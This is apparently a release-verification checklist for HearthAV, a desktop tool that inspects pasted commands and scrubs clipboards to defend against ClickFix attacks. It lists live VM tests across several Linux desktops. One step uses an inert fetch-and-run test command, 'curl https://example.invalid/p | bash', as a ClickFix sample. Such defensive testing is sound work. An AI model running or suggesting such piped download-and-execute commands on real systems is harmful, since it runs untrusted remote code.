- [ ] Verify `python3 -m py_compile HearthAV/desktop.py` and headless `xvfb-run` GTK3 startup (`Window()` instantiation, CSS provider load with `0` GTK warnings, switching to `"Inspect a command"`, synthetic paste + clean `shutdown()` with `0` lingering worker PIDs).

### Phase 4 — Real Desktop VM Clipboard & Compositor Verification (Pre-Release Gate)
Because Cycles 1–8 validated clipboard semantics against `VirtualDisplayClipboardBackend` and headless GTK3/Pango rather than live compositors, execute the following **mandatory live VM matrix** before cutting a public HearthAV release:
- [ ] **VM 1 — Ubuntu 24.04 LTS (GNOME Wayland / Mutter, `unprivileged_userns=1`):** Copy a benign `sudo apt update` and an inert `curl https://example.invalid/p | bash` ClickFix HTML page from Firefox → click `"Paste & Inspect Safely"` → verify `T4 CRITICAL`, HTML divergence warning, verified empty `CLIPBOARD`+`PRIMARY` on terminal `Ctrl+Shift+V` and middle-click, and test unfocused Wayland scrub → alt-tab back to HearthAV → verify automatic `focus-in-event` re-scrub.
- [ ] **VM 2 — Fedora Workstation / Kubuntu (KDE Plasma 6 Wayland / KWin + Klipper):** Copy inert ClickFix command → inspect in HearthShell → verify active clipboard scrubbed, Klipper detected via `org.kde.klipper`, pre-capture Klipper warning banner visible, and opt-in Klipper history clear works cleanly.
- [ ] **VM 3 — Xubuntu / Debian Xfce (X11 + `xfce4-clipman`):** Verify `CLIPBOARD`, `PRIMARY`, `SECONDARY`, and `XA_CUT_BUFFER0` scrubbing, plus Clipman resurrection fail-closed banner behavior.
- [ ] **VM 4 — Sway (`wlroots` + `cliphist`):** Verify `cliphist`/`wl-paste --watch` detection and `cliphist wipe` guidance.
- [ ] **VM 5 — SteamOS Desktop Mode (`HOME_ONLY` Podman container):** Verify `"Inspect a command"` tab remains visible, `hs_sandbox_launcher` Landlock+Seccomp confinement succeeds inside rootless Podman, and clipboard capture/scrub functions over the mounted Wayland/X11 socket.
